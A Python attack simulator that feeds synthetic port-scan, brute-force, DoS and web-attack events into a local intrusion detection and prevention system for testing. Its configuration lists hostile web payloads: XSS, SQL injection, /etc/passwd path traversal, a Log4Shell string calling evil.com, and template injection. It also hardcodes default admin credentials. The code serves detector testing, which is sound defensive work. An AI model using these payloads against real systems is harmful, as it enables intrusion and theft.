#!/usr/bin/env python3
"""
Unified Attack Simulator for IDS/IPS System
Combines Flask API and direct attack simulation capabilities
"""

import argparse
import json
import random
import time
import threading
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests
import logging
import sys

# Configure logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

class UnifiedAttackSimulator:
    """Unified attack simulator supporting both API and direct simulation modes"""
    
    def __init__(self, mode='direct', base_url="http://localhost:5000", username="admin", password="admin123"):
        """
        Initialize the unified attack simulator
        
        Args:
            mode: 'direct' or 'api' simulation mode
            base_url: Base URL for API mode
            username: Username for API authentication
            password: Password for API authentication
        """
        self.mode = mode
        self.base_url = base_url
        self.username = username
        self.password = password
        self.session = requests.Session() if mode == 'api' else None
        self.authenticated = False
        
        # Attack configurations
        self.attack_configs = {
            'port_scan': {
                'target_ips': ['192.168.1.100', '10.0.0.50', '172.16.0.25'],
                'ports': [21, 22, 23, 25, 53, 80, 110, 143, 443, 993, 995, 3389, 1433, 3306],
                'delay_range': (0.1, 0.5),
                'description': 'Port scanning simulation'
            },
            'dos_attack': {
                'target_ips': ['192.168.1.200', '10.0.0.100'],
                'endpoints': ['/api/login', '/api/data', '/dashboard', '/admin'],
                'threads': 20,
                'requests_per_thread': 50,
                'delay_range': (0.01, 0.1),
                'description': 'Denial of Service attack simulation'
            },
            'brute_force': {
                'target_ips': ['192.168.1.150', '10.0.0.75'],
                'ports': [22, 21, 25, 3389],
                'attempts_per_port': 10,
                'delay_range': (0.2, 1.0),
                'description': 'Brute force attack simulation'
            },
            'web_attacks': {
                'target_ips': ['192.168.1.175', '10.0.0.125'],
                'endpoints': ['/admin', '/wp-admin', '/phpmyadmin', '/api/secret', '/.env'],
                'payloads': [
                    '<script>alert("xss")</script>',
                    "' OR '1'='1",
                    '../../../etc/passwd',
                    '${jndi:ldap://evil.com/a}',
                    '{{7*7}}'
                ],
                'delay_range': (0.3, 0.8),
                'description': 'Web application attack simulation'
            },
            'packet_simulation': {
                'target_ips': ['192.168.1.50', '10.0.0.25'],
                'ports': [80, 443, 22, 21, 25],
                'packet_count': 100,
                'delay_range': (0.05, 0.2),
                'description': 'Packet simulation for testing'
            }
        }
        
        # Statistics
        self.stats = {
            'total_events': 0,
            'threats_detected': 0,
            'ips_blocks': 0,
            'start_time': None,
            'end_time': None
        }
        
        # Initialize components for direct mode
        if self.mode == 'direct':
            self._initialize_direct_components()
        
        logger.info(f"✅ Unified attack simulator initialized in {mode} mode")
    
    def _initialize_direct_components(self):
        """Initialize direct simulation components"""
        try:
            from intrusion_detector import IntrusionDetector
            from anomaly_detector import AnomalyDetector
            from ips_system import IPSSystem
            from logging_system import IDSSLoggingSystem
            from event_processor import create_event_processor
            
            # Initialize components
            self.detector = IntrusionDetector()
            self.anomaly_detector = AnomalyDetector()
            self.ips_system = IPSSystem()
            self.logging_system = IDSSLoggingSystem()
            self.event_processor = create_event_processor(
                self.detector, self.anomaly_detector, self.ips_system, self.logging_system
            )
            
        except ImportError as e:
            logger.error(f"Failed to initialize direct components: {e}")
            sys.exit(1)
    
    def authenticate(self):
        """Authenticate with the Flask application (API mode only)"""
        if self.mode != 'api':
            return True
            
        try:
            response = self.session.post(f"{self.base_url}/login", data={
                'username': self.username,
                'password': self.password
            })
            
            if response.status_code == 200:
                self.authenticated = True
                logger.info("✅ Authentication successful")
                return True
            else:
                logger.error(f"❌ Authentication failed: {response.status_code}")
                return False
        except Exception as e:
            logger.error(f"❌ Authentication error: {e}")
            return False
    
    def simulate_port_scan(self, target_ips=None, ports=None, delay_range=None):
        """Simulate port scanning attacks"""
        logger.info("🔍 Starting port scan simulation...")
        
        # Use defaults if not provided
        target_ips = target_ips or self.attack_configs['port_scan']['target_ips']
        ports = ports or self.attack_configs['port_scan']['ports']
        delay_range = delay_range or self.attack_configs['port_scan']['delay_range']
        
        threats_triggered = 0
        
        for ip in target_ips:
            logger.info(f"Scanning {ip}...")
            
            for port in ports:
                try:
                    if self.mode == 'api':
                        result = self._api_process_packet(ip, port, f'Port scan attempt on port {port}')
                    else:
                        result = self._direct_process_packet(ip, port, f'Port scan attempt on port {port}')
                    
                    self.stats['total_events'] += 1
                    
                    if result.get('success'):
                        threats = result.get('threats_detected', 0)
                        threats_triggered += threats
                        self.stats['threats_detected'] += threats
                        
                        if threats > 0:
                            logger.info(f"   🚨 {threats} threats detected for {ip}:{port}")
                    
                    # Random delay
                    delay = random.uniform(*delay_range)
                    time.sleep(delay)
                    
                except Exception as e:
                    logger.error(f"   ❌ Error scanning {ip}:{port}: {e}")
        
        logger.info(f"✅ Port scan completed. Threats triggered: {threats_triggered}")
        return threats_triggered
    
    def simulate_dos_attack(self, target_ips=None, endpoints=None, threads=None, 
                           requests_per_thread=None, delay_range=None):
        """Simulate Denial of Service attacks"""
        logger.info("💥 Starting DoS attack simulation...")
        
        # Use defaults if not provided
        target_ips = target_ips or self.attack_configs['dos_attack']['target_ips']
        endpoints = endpoints or self.attack_configs['dos_attack']['endpoints']
        threads = threads or self.attack_configs['dos_attack']['threads']
        requests_per_thread = requests_per_thread or self.attack_configs['dos_attack']['requests_per_thread']
        delay_range = delay_range or self.attack_configs['dos_attack']['delay_range']
        
        threats_triggered = 0
        
        def dos_worker(ip, endpoint):
            """Worker function for DoS attack"""
            local_threats = 0
            
            for i in range(requests_per_thread):
                try:
                    if self.mode == 'api':
                        result = self._api_process_request(ip, endpoint, f'user_{i}', f'DoSBot/{random.randint(1, 100)}')
                    else:
                        result = self._direct_process_request(ip, endpoint, f'user_{i}', f'DoSBot/{random.randint(1, 100)}')
                    
                    self.stats['total_events'] += 1
                    
                    if result.get('success'):
                        anomalies = result.get('anomalies_detected', 0)
                        local_threats += anomalies
                        self.stats['threats_detected'] += anomalies
                        
                        if anomalies > 0:
                            logger.info(f"   🚨 {anomalies} anomalies detected for {ip}{endpoint}")
                    
                    # Small delay
                    delay = random.uniform(*delay_range)
                    time.sleep(delay)
                    
                except Exception as e:
                    logger.error(f"   ❌ DoS request error: {e}")
            
            return local_threats
        
        # Execute DoS attack with multiple threads
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = []
            
            for ip in target_ips:
                for endpoint in endpoints:
                    for _ in range(threads // (len(target_ips) * len(endpoints)) + 1):
                        future = executor.submit(dos_worker, ip, endpoint)
                        futures.append(future)
            
            # Collect results
            for future in as_completed(futures):
                try:
                    threats_triggered += future.result()
                except Exception as e:
                    logger.error(f"❌ DoS worker error: {e}")
        
        logger.info(f"✅ DoS attack completed. Anomalies triggered: {threats_triggered}")
        return threats_triggered
    
    def simulate_brute_force(self, target_ips=None, ports=None, attempts_per_port=None, delay_range=None):
        """Simulate brute force attacks"""
        logger.info("🔓 Starting brute force simulation...")
        
        # Use defaults if not provided
        target_ips = target_ips or self.attack_configs['brute_force']['target_ips']
        ports = ports or self.attack_configs['brute_force']['ports']
        attempts_per_port = attempts_per_port or self.attack_configs['brute_force']['attempts_per_port']
        delay_range = delay_range or self.attack_configs['brute_force']['delay_range']
        
        threats_triggered = 0
        
        for ip in target_ips:
            logger.info(f"Brute forcing {ip}...")
            
            for port in ports:
                for attempt in range(attempts_per_port):
                    try:
                        if port == 22:
                            request_data = f"SSH brute force attempt {attempt + 1}"
                        elif port == 21:
                            request_data = f"FTP brute force attempt {attempt + 1}"
                        elif port == 25:
                            request_data = f"SMTP brute force attempt {attempt + 1}"
                        else:
                            request_data = f"Brute force attempt {attempt + 1} on port {port}"
                        
                        if self.mode == 'api':
                            result = self._api_process_packet(ip, port, request_data)
                        else:
                            result = self._direct_process_packet(ip, port, request_data)
                        
                        self.stats['total_events'] += 1
                        
                        if result.get('success'):
                            threats = result.get('threats_detected', 0)
                            threats_triggered += threats
                            self.stats['threats_detected'] += threats
                            
                            if threats > 0:
                                logger.info(f"   🚨 {threats} threats detected for {ip}:{port} (attempt {attempt + 1})")
                        
                        # Delay between attempts
                        delay = random.uniform(*delay_range)
                        time.sleep(delay)
                        
                    except Exception as e:
                        logger.error(f"   ❌ Brute force error for {ip}:{port}: {e}")
        
        self.stats['threats_detected'] += threats_triggered
        logger.info(f"✅ Brute force completed. Threats triggered: {threats_triggered}")
        return threats_triggered
    
    def simulate_web_attacks(self, target_ips=None, endpoints=None, payloads=None, delay_range=None):
        """Simulate web application attacks"""
        logger.info("🕷️  Starting web attack simulation...")
        
        # Use defaults if not provided
        target_ips = target_ips or self.attack_configs['web_attacks']['target_ips']
        endpoints = endpoints or self.attack_configs['web_attacks']['endpoints']
        payloads = payloads or self.attack_configs['web_attacks']['payloads']
        delay_range = delay_range or self.attack_configs['web_attacks']['delay_range']
        
        threats_triggered = 0
        
        for ip in target_ips:
            logger.info(f"Web attacking {ip}...")
            
            for endpoint in endpoints:
                for payload in payloads:
                    try:
                        if self.mode == 'api':
                            result = self._api_process_request(ip, endpoint, 'attacker', 'AttackBot/1.0', payload)
                        else:
                            result = self._direct_process_request(ip, endpoint, 'attacker', 'AttackBot/1.0')
                        
                        self.stats['total_events'] += 1
                        
                        if result.get('success'):
                            anomalies = result.get('anomalies_detected', 0)
                            threats_triggered += anomalies
                            self.stats['threats_detected'] += anomalies
                            
                            if anomalies > 0:
                                logger.info(f"   🚨 {anomalies} anomalies detected for {ip}{endpoint}")
                        
                        # Delay between attacks
                        delay = random.uniform(*delay_range)
                        time.sleep(delay)
                        
                    except Exception as e:
                        logger.error(f"   ❌ Web attack error: {e}")
        
        self.stats['threats_detected'] += threats_triggered
        logger.info(f"✅ Web attacks completed. Anomalies triggered: {threats_triggered}")
        return threats_triggered
    
    def simulate_packet_traffic(self, target_ips=None, ports=None, packet_count=None, delay_range=None):
        """Simulate packet traffic"""
        logger.info("📦 Starting packet simulation...")
        
        # Use defaults if not provided
        target_ips = target_ips or self.attack_configs['packet_simulation']['target_ips']
        ports = ports or self.attack_configs['packet_simulation']['ports']
        packet_count = packet_count or self.attack_configs['packet_simulation']['packet_count']
        delay_range = delay_range or self.attack_configs['packet_simulation']['delay_range']
        
        threats_triggered = 0
        
        for i in range(packet_count):
            ip = random.choice(target_ips)
            port = random.choice(ports)
            
            try:
                if self.mode == 'api':
                    result = self._api_process_packet(ip, port, f'Packet simulation {i+1}')
                else:
                    result = self._direct_process_packet(ip, port, f'Packet simulation {i+1}')
                
                self.stats['total_events'] += 1
                
                if result.get('success'):
                    threats = result.get('threats_detected', 0)
                    threats_triggered += threats
                    self.stats['threats_detected'] += threats
                
                delay = random.uniform(*delay_range)
                time.sleep(delay)
                
            except Exception as e:
                logger.error(f"   ❌ Packet simulation error: {e}")
        
        logger.info(f"✅ Packet simulation completed. Threats triggered: {threats_triggered}")
        return threats_triggered
    
    def simulate_mixed_attack(self):
        """Simulate mixed attack patterns"""
        logger.info("🎭 Starting mixed attack simulation...")
        
        total_threats = 0
        
        # Execute different attack types
        attack_methods = [
            (self.simulate_port_scan, {}, "Port Scan"),
            (self.simulate_brute_force, {}, "Brute Force"),
            (self.simulate_web_attacks, {}, "Web Attacks"),
            (self.simulate_dos_attack, {'threads': 5, 'requests_per_thread': 10}, "Light DoS"),
            (self.simulate_packet_traffic, {'packet_count': 20}, "Packet Traffic")
        ]
        
        for method, kwargs, name in attack_methods:
            logger.info(f"--- Executing {name} ---")
            try:
                threats = method(**kwargs)
                total_threats += threats
                logger.info(f"✅ {name} completed. Threats: {threats}")
                
                # Brief pause between attack types
                time.sleep(2)
                
            except Exception as e:
                logger.error(f"❌ {name} failed: {e}")
        
        logger.info(f"✅ Mixed attack simulation completed. Total threats: {total_threats}")
        return total_threats
    
    def _api_process_packet(self, source_ip, destination_port, request_data):
        """Process packet via API"""
        packet_data = {
            'source_ip': source_ip,
            'destination_port': destination_port,
            'timestamp': datetime.now().isoformat(),
            'request_data': request_data
        }
        
        response = self.session.post(
            f"{self.base_url}/api/process_packet",
            json=packet_data,
            timeout=10
        )
        
        if response.status_code == 200:
            return response.json()
        else:
            return {'success': False, 'error': response.status_code}
    
    def _api_process_request(self, source_ip, endpoint, user_id=None, user_agent=None, request_data=None):
        """Process request via API"""
        request_data_dict = {
            'source_ip': source_ip,
            'endpoint': endpoint,
            'timestamp': datetime.now().isoformat()
        }
        
        if user_id:
            request_data_dict['user_id'] = user_id
        if user_agent:
            request_data_dict['user_agent'] = user_agent
        if request_data:
            request_data_dict['request_data'] = request_data
        
        response = self.session.post(
            f"{self.base_url}/api/process_request",
            json=request_data_dict,
            timeout=10
        )
        
        if response.status_code == 200:
            return response.json()
        else:
            return {'success': False, 'error': response.status_code}
    
    def _direct_process_packet(self, source_ip, destination_port, request_data):
        """Process packet directly"""
        return self.event_processor.process_packet_event(
            source_ip, destination_port, datetime.now().isoformat(), request_data
        )
    
    def _direct_process_request(self, source_ip, endpoint, user_id=None, user_agent=None, request_data=None):
        """Process request directly"""
        return self.event_processor.process_request_event(
            source_ip, endpoint, datetime.now().isoformat(), user_id, user_agent
        )
    
    def check_system_status(self):
        """Check system status and statistics"""
        try:
            if self.mode == 'api':
                # Get system statistics via API
                response = self.session.get(f"{self.base_url}/api/event_processor/statistics")
                if response.status_code == 200:
                    stats = response.json()
                    logger.info("📊 System Statistics:")
                    logger.info(f"   Event Processor: {stats.get('event_processor', {}).get('total_events_processed', 0)} events")
                    logger.info(f"   Threats Detected: {stats.get('event_processor', {}).get('threats_detected', 0)}")
                    logger.info(f"   IPS Blocks: {stats.get('event_processor', {}).get('ips_blocks_triggered', 0)}")
                
                # Get IPS status
                response = self.session.get(f"{self.base_url}/api/ips_stats")
                if response.status_code == 200:
                    ips_stats = response.json()
                    logger.info(f"🛡️  IPS Status:")
                    logger.info(f"   Blocked IPs: {ips_stats.get('blocked_count', 0)}")
                    logger.info(f"   Auto-blocking: {'Enabled' if ips_stats.get('auto_block_enabled') else 'Disabled'}")
                
                # Get recent alerts
                response = self.session.get(f"{self.base_url}/api/event_processor/alerts?limit=10")
                if response.status_code == 200:
                    alerts = response.json()
                    logger.info(f"🚨 Recent Alerts: {alerts.get('total', 0)}")
            else:
                # Get statistics directly
                stats = self.event_processor.get_processing_statistics()
                logger.info("📊 System Statistics:")
                logger.info(f"   Event Processor: {stats.get('event_processor', {}).get('total_events_processed', 0)} events")
                logger.info(f"   Threats Detected: {stats.get('event_processor', {}).get('threats_detected', 0)}")
                logger.info(f"   IPS Blocks: {stats.get('event_processor', {}).get('ips_blocks_triggered', 0)}")
                
                # Get logging system statistics
                log_stats = self.logging_system.get_log_statistics()
                logger.info(f"📝 Logging System:")
                logger.info(f"   Total Logs: {log_stats.get('total_logs', 0)}")
                logger.info(f"   Blocked Attacks: {log_stats.get('blocked_count', 0)}")
                
                # Get IPS statistics
                ips_stats = self.ips_system.get_ips_statistics()
                logger.info(f"🛡️  IPS Status:")
                logger.info(f"   Blocked IPs: {ips_stats.get('blocked_count', 0)}")
                
                # Get recent alerts
                alerts = self.event_processor.get_dashboard_alerts(5)
                logger.info(f"🚨 Recent Alerts: {len(alerts)}")
                
        except Exception as e:
            logger.error(f"❌ Error checking system status: {e}")
    
    def print_simulation_summary(self):
        """Print simulation summary statistics"""
        duration = (self.stats['end_time'] - self.stats['start_time']).total_seconds() if self.stats['start_time'] and self.stats['end_time'] else 0
        
        logger.info("\n" + "="*60)
        logger.info("ATTACK SIMULATION SUMMARY")
        logger.info("="*60)
        logger.info(f"Mode: {self.mode}")
        logger.info(f"Duration: {duration:.2f} seconds")
        logger.info(f"Total Events: {self.stats['total_events']}")
        logger.info(f"Threats Detected: {self.stats['threats_detected']}")
        logger.info(f"IPS Blocks: {self.stats['ips_blocks']}")
        
        if self.stats['total_events'] > 0:
            detection_rate = (self.stats['threats_detected'] / self.stats['total_events']) * 100
            logger.info(f"Detection Rate: {detection_rate:.1f}%")
        
        logger.info("="*60)
    
    def run_attack_simulation(self, attack_type, **kwargs):
        """Run the specified attack simulation"""
        logger.info(f"🚀 Starting {attack_type} attack simulation in {self.mode} mode...")
        self.stats['start_time'] = datetime.now()
        
        try:
            # Authenticate if in API mode
            if self.mode == 'api' and not self.authenticate():
                logger.error("❌ Failed to authenticate. Cannot continue.")
                return False
            
            # Run the specified attack
            if attack_type == 'port_scan':
                self.simulate_port_scan(**kwargs)
            elif attack_type == 'dos_attack':
                self.simulate_dos_attack(**kwargs)
            elif attack_type == 'brute_force':
                self.simulate_brute_force(**kwargs)
            elif attack_type == 'web_attacks':
                self.simulate_web_attacks(**kwargs)
            elif attack_type == 'packet_simulation':
                self.simulate_packet_traffic(**kwargs)
            elif attack_type == 'mixed_attack':
                self.simulate_mixed_attack()
            else:
                logger.error(f"❌ Unknown attack type: {attack_type}")
                return False
            
            self.stats['end_time'] = datetime.now()
            
            # Check system status after attack
            logger.info("\n📋 Checking system status after attack...")
            self.check_system_status()
            
            # Print summary
            self.print_simulation_summary()
            
            logger.info("✅ Attack simulation completed successfully!")
            return True
            
        except KeyboardInterrupt:
            logger.info("\n⚠️  Attack simulation interrupted by user")
            self.stats['end_time'] = datetime.now()
            self.print_simulation_summary()
            return True
        except Exception as e:
            logger.error(f"❌ Attack simulation failed: {e}")
            self.stats['end_time'] = datetime.now()
            self.print_simulation_summary()
            return False


def main():
    """Main function to run attack simulations"""
    parser = argparse.ArgumentParser(description='Unified IDS/IPS Attack Simulation Tool')
    parser.add_argument('attack_type', 
                       choices=['port_scan', 'dos_attack', 'brute_force', 'web_attacks', 'packet_simulation', 'mixed_attack'],
                       help='Type of attack to simulate')
    parser.add_argument('--mode', choices=['direct', 'api'], default='direct',
                       help='Simulation mode: direct (no Flask) or api (via Flask)')
    parser.add_argument('--url', default='http://localhost:5000',
                       help='Base URL of the IDS/IPS system (API mode only)')
    parser.add_argument('--username', default='admin',
                       help='Username for authentication (API mode only)')
    parser.add_argument('--password', default='admin123',
                       help='Password for authentication (API mode only)')
    parser.add_argument('--threads', type=int, default=20,
                       help='Number of threads for DoS attacks')
    parser.add_argument('--requests', type=int, default=50,
                       help='Requests per thread for DoS attacks')
    parser.add_argument('--attempts', type=int, default=10,
                       help='Attempts per port for brute force')
    parser.add_argument('--packets', type=int, default=100,
                       help='Number of packets for packet simulation')
    parser.add_argument('--verbose', '-v', action='store_true',
                       help='Enable verbose logging')
    
    args = parser.parse_args()
    
    if args.verbose:
        logging.getLogger().setLevel(logging.DEBUG)
    
    # Create simulator
    simulator = UnifiedAttackSimulator(
        mode=args.mode,
        base_url=args.url,
        username=args.username,
        password=args.password
    )
    
    # Prepare attack parameters
    attack_params = {}
    if args.attack_type == 'dos_attack':
        attack_params = {
            'threads': args.threads,
            'requests_per_thread': args.requests
        }
    elif args.attack_type == 'brute_force':
        attack_params = {
            'attempts_per_port': args.attempts
        }
    elif args.attack_type == 'packet_simulation':
        attack_params = {
            'packet_count': args.packets
        }
    
    # Run simulation
    success = simulator.run_attack_simulation(args.attack_type, **attack_params)
    
    if success:
        print("\n🎉 Attack simulation completed!")
        if args.mode == 'api':
            print("Check the IDS/IPS dashboard and logs for results.")
            print(f"Access: {args.url}")
        else:
            print("Direct simulation completed. Check the system logs for results.")
            print("You can access the Flask dashboard at: http://localhost:5000")
    else:
        print("\n❌ Attack simulation failed!")
        print("Check the logs above for error details.")
    
    return 0 if success else 1


if __name__ == "__main__":
    exit(main())
